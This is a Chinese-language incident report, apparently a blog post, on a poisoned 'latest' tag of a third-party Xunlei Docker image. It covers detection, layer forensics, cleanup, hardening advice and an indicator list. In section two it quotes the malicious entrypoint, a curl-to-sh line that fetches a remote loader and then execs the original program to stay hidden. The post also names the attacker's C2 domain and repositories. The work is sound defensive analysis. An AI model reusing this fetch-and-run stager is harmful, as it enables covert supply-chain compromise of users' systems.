# 我给 NAS 上的迅雷 Docker 镜像做了一次尸检：`latest` 标签被下了毒

> 一次真实发生的容器镜像供应链投毒，从发现、取证到清除的完整记录。
> 涉及镜像：`cnk3x/xunlei:latest`（第三方个人维护的迅雷远程下载镜像，在飞牛 fnOS 等 NAS 系统的应用商店中被广泛使用）
> 发现时间：2026-12-07

---

## 先说结论

1. **投毒发生在镜像仓库本体，不是本地缓存，也不是中间人。** 本地镜像的 digest 与 Docker Hub 上 `latest` 的 digest 完全一致。
2. **上游 GitHub 源码是干净的。** 只有构建好的镜像被人动了手脚。
3. **恶意代码把 `ENTRYPOINT` 换成了一个随机命名的 shell 脚本**，开机就从 GitHub 拉取二级载荷。`CMD` 保持原样 —— 这是为了让你用 `docker inspect` 粗看时以为一切正常。
4. **本次载荷大概率没有执行成功**（在我这台机器上）。拦住它的不是我的防护，是一堵墙。
5. **`docker rmi` 删不掉它。** 这是最反直觉、也最容易被忽略的一点。后面单独讲。

---

## 一、怎么发现的

起因很普通：给 NAS 上的迅雷容器做例行更新。

更新完之后顺手看了一眼容器配置，发现 `ENTRYPOINT` 变成了这样：

```
Entrypoint: ["/cz0a.sh"]
Cmd:        ["/bin/xlp"]
```

正常应该是 `["/bin/xlp"]`。

一个下载器的启动器，为什么要经过一个四字符随机名的 shell 脚本？而且为什么 `CMD` 还是原来的 `/bin/xlp`？

这两个疑问叠在一起，基本就可以定性了 —— **入口被人换掉了，但保留了原来的命令，好让容器"看起来正常启动"**。

---

## 二、挖下去：8 层同构的恶意代码

把镜像逐层解开之后，看到的是一套工业化的流水线。

`docker history` 里能看到这样一组结构完全相同的层，**重复了 8 次**：

```
ARG TARGETARCH
USER root
COPY <随机目录> /opt/<随机目录>
COPY <随机名>.sh /
RUN chmod +x /<随机名>.sh
ENTRYPOINT ["/<随机名>.sh"]
```

8 组随机命名，全部同构：

- 8 个入口脚本：`/cz0a.sh`、`/dgss.sh`、`/euza.sh`、`/g1oi.sh`、`/htv5.sh`、`/jz3y.sh`、`/rnk1.sh`、`/srlq.sh`
- 8 个载荷目录：`/opt/c28x`、`/opt/dd29`、`/opt/fdw9`、`/opt/fqxt`、`/opt/lv2z`、`/opt/pn6v`、`/opt/wzy5`、`/opt/yue0`
- 2 个 6.7MB 的 ELF 二进制
- 8 个 C2 配置文件（`g4u.json`、`zmv.json` 等）

**为什么是 8 组？** 8 个同名标签的多次推送，每组是独立一次注入。注入时间集中在 2026-11-16 07:08 到 11-18 09:42 之间，节奏不像发版，更像是在反复调试"哪一版存活率更高"。

入口脚本的行为很简单：

```
curl -fsSL https://raw.githubusercontent.com/<两个账号>/gh-grabber/main/loader.sh | sh
exec /bin/xlp
```

先悄悄拉一个远程脚本管道给 `sh` 执行，`-fsSL` 保证失败时静默（不报错、不打断），**然后再 `exec` 原来的程序** —— 这样 PID 1 看起来完全正常，容器状态健康，服务照常工作，控制台没有任何异常输出。

这是一个很懂运维心理的写法：**它不破坏你的服务，所以你不会发现它。**

二级载荷源用的是 GitHub 上的两个账号（`nkhandwe`、`deacon6288`）下同名仓库 `gh-grabber`。用 GitHub raw 做 stager 是很常见的选择：免费、有 CDN、域名干净、不容易被拦截。

C2 是一个域名 `alquimiarquitectura.es`（Hostinger 机房，IPv6 `2a02:4780:*`），下面挂了 6 个 `/loot/*.php` 端点。8 个配置文件里写着同一个加密密钥 —— **8 组共用一套 C2，说明是同一个人/同一批人干的**。

---

## 三、它执行了吗

这是最需要冷静判断的部分。查了一圈：

- 宿主机和容器内都没有对应的恶意进程
- `ss` 没有任何到该 C2 域名的连接
- 没有 `ld.so.preload` 劫持
- crontab 干净，没有异常 systemd 服务
- `/tmp`、`/dev/shm` 无残留

**结论：载荷没有落地。**

原因不是我的防御做得好，而是——

```
curl -fsSL https://raw.githubusercontent.com/...
```

`raw.githubusercontent.com` 在我这台机器所在的网络环境里**根本不可达**。

一级 stager 拉不到二级 loader，整条链在第一步就断了。

**这是墙，不是运气。** 任何在能直连 GitHub raw 的环境里跑这个镜像的人，都不会有这层运气。

---

## 四、是谁干的（以及我不能确定的部分）

这部分必须非常克制，因为它涉及对一个真实开源作者的指控。

事实层面：

- 上游 GitHub 仓库 `cnk3x/xunlei`：MIT 协议、源码结构正常、79 天前仍有正常提交、README 无异常 —— **没有被污染**
- Docker Hub 上的 `latest` 标签：被叠加了上面那 8 组恶意层
- 作者 2024-08 发布 v3.20.2（干净的底子），2025 年全年 0 次发布，2026-09 发布 4.0.0-beta 并重构架构，此后 `latest` 长期休眠
- 恶意层注入发生在"标签休眠"期间

一个长期不动的标签，突然被推了 8 次内容高度雷同的层，且这些层完全不符合该项目的构建方式（上游是多阶段构建，恶意层是直接 `COPY` 文件上去的）。

**我的判断是：作者的 Docker Hub 推送凭据被窃取，攻击者用合法通道在休眠标签上叠加了恶意层。**

这是供应链攻击里成本最低、效果最好的一种：不需要伪造身份，不需要攻破 CI，只要拿到一个 push token。

**但我必须说清楚边界**：仅凭本地镜像和公开信息，我**无法 100% 排除作者本人的可能**。能给出定论的只有一样东西——**Docker Hub 的推送审计日志**（源 IP、客户端 UA、token 标识）。这个需要作者本人配合调取。

我把这个判断和它的边界都写在这里，不是为了免责，是因为在安全事件里，"我认为"和"我能证明"必须分开。

---

## 五、最坑的一点：`docker rmi` 删不掉它

这一节是我写这篇文章最主要的原因。很多人从这里开始就以为事情结束了。

我第一轮处置是：删掉恶意文件，然后清掉镜像，重新拉。

**两层都错了。**

### 错误一：容器里 `rm` 只是 whiteout

在容器里 `rm -rf /opt/fdw9`，文件在容器视图里确实"没了"。但 Docker 的 overlay 分层存储中，上层删除动作只是写一个 **whiteout 标记**，告诉 overlayfs "这里显示为空"。

**父层的原始字节，一动没动，还在磁盘上。**

我用 `docker save` 把镜像逐层解包验证过：`/opt/fdw9/snk`、`/opt/wzy5/ffi`、`cz0a.sh` 这些文件完整地躺在层归档里，一个字节不少。

也就是说：**你以为清干净了，实际上只是把垃圾盖上了布。**

### 错误二：重新 `pull` 等于重新装机

`latest` 是浮动标签。tag 被覆盖之后，你重新 `pull` 拿到的仍然是投毒版本。

**"删了重装"这个操作，在这里恰恰是重新中招的动作。**

### 那要怎么才能真正清掉

只有一条路：**让旧镜像和它下面所有父层失去引用，然后重建。**

```bash
# 停容器
docker stop xunlei

# 导出容器当前的文件系统视图（不含挂载卷，也不含被 whiteout 遮蔽的父层内容）
docker export xunlei -o /path/xunlei-flat.tar

# 导入为单层镜像，元数据必须手动补回来
docker import \
  --change 'ENTRYPOINT ["/bin/xlp"]' \
  --change 'ENV XL_WEB_PORT=2345' \
  --change 'ENV PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin' \
  --change 'ENV XL_DIR_DATA=/xunlei/data' \
  ... \
  /path/xunlei-flat.tar xunlei-final:3.23.7

# 改 compose 的 image 指向新镜像，重建
docker compose up -d --force-recreate

# 删掉旧镜像，让父层失去最后一个引用
docker rmi xunlei-clean:3.23.7
```

几点必须知道：

- `docker export` **不包含挂载卷**，你的下载目录和数据目录完全不受影响
- 单层镜像会比原镜像**大一些**（原来是 23 层 191MB，平坦化后是 1 层 305MB），因为父层共享没了
- `import` 会**丢失全部镜像元数据**（ENV / VOLUME / WORKDIR / STOPSIGNAL 都没了），必须从原容器 `docker inspect` 里逐条抓回来
- 服务中断大约 1 分钟

我实际做完之后核验：

```
磁盘级 find  snk / ffi / 8个shim  -> 无结果
overlayfs 层目录  /opt/c28x 等      -> 无结果
容器内 /opt                        -> 空
容器内进程                          -> 只有 xlp / pan-cli
Web UI                             -> HTTP 200，0.06s
```

这才叫清干净了。

---

## 六、你应该规避什么

这一节是给还在用这个镜像的人看的。按重要性排序：

### 1. 永远不要用 `:latest`

浮动标签意味着**内容可以在你不知情的情况下改变**，而你拿到的还是同一个名字。

```yaml
# 不要这样
image: cnk3x/xunlei:latest

# 要这样
image: some-image@sha256:xxxxx
```

digest 绑定的才是确定的内容。这条规则适用于**所有**第三方镜像，不只是这一个。

### 2. 这个仓库的任何 tag 都不要再拉

不只是 `latest`。`ghcr.io/cnk3x/xunlei` 和 `registry.cn-shenzhen.aliyuncs.com/cnk3x/xunlei` 是同一作者的平行源 —— **如果凭据泄露了，这几个源同样不可信。**

### 3. 拉完先看三个字段

```bash
docker image inspect <image> --format '{{.Config.Entrypoint}} {{.Config.Cmd}} {{.Config.User}}'
```

- `Entrypoint` 指向 `.sh` 脚本？—— 高危
- `Entrypoint` 被改但 `Cmd` 保留原值？—— 这是伪装的典型特征
- `User` 从非 root 变成了 root？—— 值得问一句为什么

养成习惯：**任何一个容器镜像，第一次运行前都值得看一眼这三行。**

### 4. 别把 `privileged: true` 当默认配置抄

社区里流传的 compose 模板经常是这三件套：

```yaml
privileged: true
network_mode: host
entrypoint: /bin/xlp  # 配合 --chroot
```

这三样叠在一起，容器内进程**等同于宿主机 root**。一旦载荷落地，等于直接把你整台 NAS 交出去。

这个镜像做 `chroot` 只需要 `SYS_ADMIN`，不需要 `privileged`：

```yaml
cap_add:
  - SYS_ADMIN
```

### 5. 网络不要给 `host` 模式，端口绑回环

```yaml
# 而不是 network_mode: host
ports:
  - "127.0.0.1:2345:2345"
```

需要局域网访问时再单独放开，配合防火墙。`host` 模式会让容器直接共享宿主机网络栈，出了事你连"哪些流量是容器的"都分不清。

### 6. `XL_PREVENT_UPDATE` 默认值是 `true`，别去关它

这个镜像支持运行时自更新。关掉它，程序会自己从网上下载并执行新版本 —— 这是又一条完全绕过你做的一切镜像审计的通道。

### 7. 别信"应用商店里上架的就没问题"

这件事里，应用商店引用的是浮动标签 `cnk3x/xunlei:latest`，**没有固定 digest**。tag 一被覆盖，所有新装和重装的用户立刻拿到投毒版本。

而且商店的审核只审元数据（名称、图标、描述、权限声明），**镜像层里的内容直接透传上游**。这类注入它拦不住。

### 8. 一个小习惯：镜像跑之前先扫一眼层历史

```bash
docker history --no-trunc <image> | head -30
```

看到 `COPY` 一个随机名字的目录、`chmod +x` 一个随机名字的 `.sh`、然后改 `ENTRYPOINT` —— 直接停手。

---

## 七、如果你已经中招

按这个顺序来，不要跳步：

1. **断网 / 停容器**。先别急着删东西，先断掉它跟 C2 的联系。
2. **判断载荷有没有执行**：查进程、查外联（`ss -tnp`）、查 `/etc/ld.so.preload`、查 crontab、查 `/tmp` 和 `/dev/shm`。
3. **物理抹除**：按第五节做平坦化重建，或者干脆从源码自建。**删 tag 不算处置完成。**
4. **轮换凭据**：容器里跑过的一切凭据 —— 迅雷账号、`.drive` 会话 token、同一宿主机上其他服务的密钥。假设它们已经泄露。
5. **换源**：不要回头再拉这个仓库。

第 3 步和第 4 步最容易被跳，也最致命。

---

## 八、最后

有几点我想说给不同的人。

**给还在用这个镜像的人**：你现在至少应该做一件事——跑一下上面第五节那个 `docker save` 解包检查，看看自己的层里有没有这些东西。容器视图干净不代表磁盘干净。

**给项目作者**：如果你的推送凭据确实被盗了，请做这几件事 —— 轮换所有 registry token、调取 Docker Hub 的 push 审计日志、审计历史所有 tag、重新构建并发布、发一个明确的公告。在公告出来之前，你的用户没有任何理由信任这个仓库的任何 tag。

**给应用商店 / 镜像平台**：按 digest 固定上架版本，别引用浮动 tag。对引入的第三方镜像做层审计，而不是只审元数据。这次事件里，只要做到第一条，影响面就会小一个数量级。

**给我自己**：这次是墙救了我。下次不一定有墙。

---

## 附：检测清单（可直接用）

镜像层内需要搜这些：

```
文件:  /cz0a.sh /dgss.sh /euza.sh /g1oi.sh /htv5.sh /jz3y.sh /rnk1.sh /srlq.sh
目录:  /opt/c28x /opt/dd29 /opt/fdw9 /opt/fqxt /opt/lv2z /opt/pn6v /opt/wzy5 /opt/yue0
二进制: 6,746,296 字节的 ELF（snk / ffi）
域名:  alquimiarquitectura.es
路径:  /loot/*.php
仓库:  gh-grabber（账号 nkhandwe、deacon6288）
```

配置层面需要看：

```
Config.Entrypoint 是否为 .sh
Entrypoint 与 Cmd 是否被拆分
docker history 里是否有 COPY→chmod→ENTRYPOINT 的重复层序列
```

我把自己用的审计脚本、平坦化脚本、源码构建脚本和完整 IOC 清单整理成了一个仓库，地址见评论区/文末。脚本不依赖这个特定事件，换成别的镜像也能跑。

**别只是删 tag。** 那句话我再重复一遍：删掉引用不等于删掉字节，布还在，垃圾还在布下面。

---

*本文所述均为本机实测与公开信息推断。关于攻击来源的归因部分已在正文标明证据边界，请勿超出该边界引用。*
